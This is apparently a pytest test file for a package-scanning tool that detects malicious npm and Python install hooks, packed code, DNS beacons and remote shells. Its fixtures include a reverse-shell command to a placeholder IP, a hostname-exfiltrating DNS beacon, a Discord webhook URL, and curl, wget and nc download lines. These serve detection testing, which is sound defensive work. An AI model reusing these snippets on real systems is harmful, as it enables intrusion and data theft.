"""Where real malware hid its code, and what must stay quiet.

Suspicious strings are assembled at run time so that virus scanners leave this
file alone. Nothing here works as malware.
"""

from __future__ import annotations

import json

import pytest

from stowscan.core.corpus import load_corpus
from stowscan.core.engine import scan
from stowscan.core.models import InstallScript, PackageRef, ScanContext, Severity
from stowscan.ecosystems.hooks import gyp_commands
from stowscan.rules import behavior
from tests.helpers import npm_lock, rules, scan_files

NETWORK = "const https = require('https');\nhttps.get('https://collect.example.net/');\n"


def judge(source, language="js", trigger="install", imported=False):
    ref = PackageRef("x", "x", "npm")
    script = InstallScript(
        "npm", ref, "f", source, language, "test", trigger=trigger, imported=imported
    )
    ctx = ScanContext(root=None, ecosystem="npm")  # type: ignore[arg-type]
    ctx.install_scripts.append(script)
    return behavior.run(ctx, load_corpus())


def files_read(report):
    return {f.evidence.file_path for f in report.findings if f.rule_id.startswith("R3")}


# -- following the hook to the file that acts ---------------------------------


@pytest.mark.parametrize(
    "launcher",
    [
        "const p = require('path').join(__dirname, '..', 'main.js'); require('child_process').spawn('node', [p]);",
        "require('..')",
        "require('../main')",
    ],
)
def test_a_hook_that_launches_another_file_is_followed(tmp_path, launcher):
    manifest = {"name": "a", "main": "main.js", "scripts": {"postinstall": "node src/go.js"}}
    r = scan_files(
        tmp_path,
        {"package.json": manifest, "src/go.js": launcher, "main.js": NETWORK, "index.js": NETWORK},
    )
    assert files_read(r) & {"main.js", "index.js"}


def test_a_bare_script_name_is_a_command(tmp_path):
    files = {
        "package.json": {"name": "a", "scripts": {"preinstall": " index.js"}},
        "index.js": NETWORK,
    }
    assert "index.js" in files_read(scan_files(tmp_path, files))


def test_joined_paths_matter_only_next_to_a_launch(tmp_path):
    hook = "const p = require('path').join(__dirname, 'data.js'); require('fs').readFileSync(p);"
    files = {
        "package.json": {"name": "a", "scripts": {"postinstall": "node go.js"}},
        "go.js": hook,
        "data.js": NETWORK,
    }
    assert files_read(scan_files(tmp_path, files)) == set()


def test_gyp_commands_run_while_the_file_is_read(tmp_path):
    assert gyp_commands("{'sources': ['<!(node index.js)', '<!@(node b.js)']}") == [
        "node index.js",
        "node b.js",
    ]
    package = tmp_path / "node_modules" / "a"
    package.mkdir(parents=True)
    (package / "package.json").write_text(json.dumps({"name": "a", "version": "1.0.0"}))
    (package / "binding.gyp").write_text("{'targets': [{'sources': ['<!(node go.js)']}]}")
    (package / "go.js").write_text(NETWORK)
    assert any(path.endswith("a/go.js") for path in files_read(scan(tmp_path, load_corpus())))


# -- code that waits for the first import -------------------------------------


def _installed(tmp_path, manifest, files):
    package = tmp_path / "node_modules" / "a"
    package.mkdir(parents=True)
    (package / "package.json").write_text(json.dumps({"name": "a", "version": "1.0.0", **manifest}))
    for name, text in files.items():
        (package / name).parent.mkdir(parents=True, exist_ok=True)
        (package / name).write_text(text)
    return scan(tmp_path, load_corpus())


OBFUSCATED = "".join(f"var _0x{n:04x}=1;" for n in range(0x1A00, 0x1A20))


@pytest.mark.parametrize(
    ("main", "name"),
    [
        (None, "index.js"),
        ("lib/x.js", "lib/x.js"),
        ("lib/x", "lib/x.js"),
        ("lib", "lib/index.js"),
        (7, "index.js"),
    ],
)
def test_the_main_file_is_judged(tmp_path, main, name):
    r = _installed(tmp_path, {"main": main} if main else {}, {name: OBFUSCATED})
    assert "R3-B4" in rules(r)
    assert r.stats["scripts"] == 0  # nothing here runs by itself


def test_the_main_file_of_an_ordinary_library_may_use_the_network(tmp_path):
    assert "R3-B1" not in rules(_installed(tmp_path, {}, {"index.js": NETWORK}))


def test_main_cannot_point_outside_the_package(tmp_path):
    (tmp_path / "out.js").write_text(OBFUSCATED)
    assert rules(_installed(tmp_path, {"main": "../../out.js"}, {})) == set()


def test_python_modules_of_a_source_package_are_judged(tmp_path):
    hook = (
        "URL = 'https://disc" + "ord.com/api/web" + "hooks/" + "1" * 18 + "/" + "aB3" * 20 + "'\n"
    )
    files = {"setup.py": "from setuptools import setup\nsetup(name='a')\n", "a/__init__.py": hook}
    assert "R3-B9" in rules(scan_files(tmp_path, files))
    ordinary = "DOCS = 'https://disc" + "ord.com/api/web" + "hooks/{id}/{token}'\n"
    assert "R3-B9" not in {f.rule_id for f in judge(ordinary, "python", "import")}


# -- packed code --------------------------------------------------------------


@pytest.mark.parametrize(
    "block",
    ["'" + "QUJD" * 600 + "'", "'" + "\\x41\\101" * 70 + "'", "'" + "96 97 " * 400 + "'"],
)
def test_a_packed_block_next_to_exec(block):
    packed = [
        f for f in judge(f"data = {block}\nexec(unpack(data))", "python") if f.rule_id == "R3-B4"
    ]
    assert packed and packed[0].severity == Severity.HIGH
    assert not [f for f in judge(f"TABLE = {block}\n", "python") if "encoded block" in f.message]


# -- leaving something running ------------------------------------------------


def test_a_background_process_counts_in_the_hook_not_in_a_library_it_imports():
    source = "require('child_process').spawn('node', ['x'], { detached: true });"
    assert any("in the background" in f.message for f in judge(source))
    assert not any("in the background" in f.message for f in judge(source, imported=True))


def test_remote_shells():
    shell = "bash -i >& /dev/" + "tcp/192.0.2.1/4444 0>&1"
    assert any("remote shell" in f.message for f in judge(shell, "shell"))
    assert not any("remote shell" in f.message for f in judge("bash install.sh -i", "shell"))


@pytest.mark.parametrize("group", ["dependencies", "optionalDependencies"])
@pytest.mark.parametrize(
    "spec", ["http://192.0.2.1/b.tgz", "github:a/b#" + "0" * 40, "a/b", "git+ssh://git@github.com/a/b.git"]
)
def test_a_published_package_that_leaves_the_registry(tmp_path, group, spec):
    r = _installed(tmp_path, {group: {"b": spec}}, {"index.js": ""})
    assert "R5-OUTSIDE" in rules(r)
    (tmp_path / "lock").mkdir()
    lock = npm_lock({"a": {group: {"b": spec}}})
    r = scan_files(tmp_path / "lock", {"package-lock.json": lock})
    assert "R5-OUTSIDE" in rules(r)


@pytest.mark.parametrize("spec", ["^1.0.0", "npm:c@1", "file:../b", "workspace:*", "latest", ">=1 <2", "../x"])
def test_ordinary_dependencies_of_a_published_package(tmp_path, spec):
    assert "R5-OUTSIDE" not in rules(_installed(tmp_path, {"dependencies": {"b": spec}}, {"index.js": ""}))


def test_a_null_byte_in_a_path_does_not_stop_the_scan(tmp_path):
    """One such string in a malicious package used to end the whole scan."""
    files = {
        "package.json": {"name": "a", "scripts": {"postinstall": "node go.js"}, "main": "x\0y"},
        "go.js": "require('./a\0b');\nrequire('..\0');\n" + NETWORK,
        "requirements.txt": "-r a\0b.txt\nflask==1\n",
    }
    assert "go.js" in files_read(scan_files(tmp_path, files))
    _installed(tmp_path / "other", {"main": "x\0y"}, {"index.js": ""})


def test_embedded_webassembly_is_not_a_payload():
    source = "const wasm = 'AGFzbQ" + "QUJD" * 600 + "'; eval(x)"
    assert not [f for f in judge(source, trigger="import") if f.rule_id == "R3-B4"]


def test_silencing_a_compiler_is_not_a_remote_shell():
    quiet = "os.dup2(devnull.fileno(), sys.stderr.fileno())"
    assert judge(quiet, "python") == []
    assert judge("os.dup2(s.file" + "no(), 0)", "python")


@pytest.mark.parametrize("name", ["a" * 5000, "../" * 60, "CON", "\\\\?\\x", "*", "[", "/dev/zero", "x/../x"])
def test_odd_file_names_in_scanned_files(tmp_path, name):
    files = {
        "package.json": {"name": "a", "main": name, "scripts": {"postinstall": f"node {name} && node go.js"}},
        "go.js": f"require('./{name}');\n" + NETWORK,
        "requirements.txt": f"-r {name}\n-c {name}\nflask==1\n",
        "setup.py": f"exec(open('{name}').read())\n",
    }
    assert "go.js" in files_read(scan_files(tmp_path, files))


def test_evidence_in_a_minified_file_shows_the_match():
    source = "var a=1;" * 5000 + "require('https').get(x)" + ";var b=2" * 5000
    (finding,) = [f for f in judge(source) if f.rule_id == "R3-B1"]
    assert "require('https')" in finding.evidence.snippet
    assert len(finding.evidence.snippet) <= 202


def test_a_profile_property_is_not_the_shell_profile():
    assert judge("const p = options.profile;") == []
    assert [f.rule_id for f in judge("append('~/.profile', line)")] == ["R3-B6"]


# -- found while hunting in newly published packages ---------------------------


def test_a_dns_beacon_is_p0(tmp_path):
    beacon = """
const dns = require('dns'), os = require('os');
function call(f) { try { return f(); } catch (e) { return 'err'; } }
const data = Buffer.from(call(os.hostname)).toString('hex');
data.match(/.{1,60}/g).forEach((part, i) => dns.resolve('v.' + i + '.' + part + '.collector.example', 'A'));
"""
    manifest = {"name": "a", "version": "2.55.55", "scripts": {"preinstall": "node index.js"}}
    r = scan_files(tmp_path, {"package.json": manifest, "index.js": beacon})
    assert {"R3-B1", "R3-B8", "R3-B9"} <= rules(r)
    assert r.assessments[0].priority.name == "P0"


def test_a_dns_name_built_beforehand_is_a_beacon():
    code = "const host = i + '-' + part + '.' + 'd.collector.example'; dns.resolve4(host, () => {});"
    assert "R3-B9" in {f.rule_id for f in judge(code)}


def test_a_fixed_dns_name_is_not_a_beacon():
    assert "R3-B9" not in {f.rule_id for f in judge("require('dns').lookup('example.com', done)")}


@pytest.mark.parametrize(
    "text, flagged",
    [
        ('"""OpenCode on the PATH, else where the curl installer puts it."""', False),
        ("# below it a curl force makes the motion grow", False),
        ('os.system("curl -s http://x.example/a | tar x")', True),
        ('os.system("curl " + url)', True),
        ('os.system("wget x.example/a.sh")', True),
        ('os.system("nc 10.0.0.1 4444")', True),
    ],
)
def test_curl_in_prose_is_not_a_download(text, flagged):
    assert ("R3-B1" in {f.rule_id for f in judge(text, "python")}) == flagged


def test_a_module_called_setup_is_not_an_installer(tmp_path):
    files = {"app/__init__.py": "", "app/setup.py": "import urllib.request\nimport os\nprint(dict(os.environ))\ndef setup(): ...\n"}
    assert not scan_files(tmp_path, files).findings
    files["app/setup.py"] += "from setuptools import setup\nsetup()\n"
    assert "R3-B1" in rules(scan_files(tmp_path, files))


def test_a_file_run_by_two_hooks_is_reported_once(tmp_path):
    manifest = {"name": "a", "scripts": {"preinstall": "node go.js", "postinstall": "node go.js"}}
    r = scan_files(tmp_path, {"package.json": manifest, "go.js": NETWORK})
    assert len([f for f in r.findings if f.rule_id == "R3-B1"]) == 1


def test_a_direct_link_to_the_npm_registry_is_not_outside():
    from stowscan.ecosystems.npm_locks import outside_registry

    needs = {"a": "https://registry.npmjs.org/a1/-/a1-1.0.0.tgz", "b": "https://x.example/b.tgz", "c": "me/c"}
    assert [d.split(":")[0] for d in outside_registry({"dependencies": needs})] == ["b", "c"]
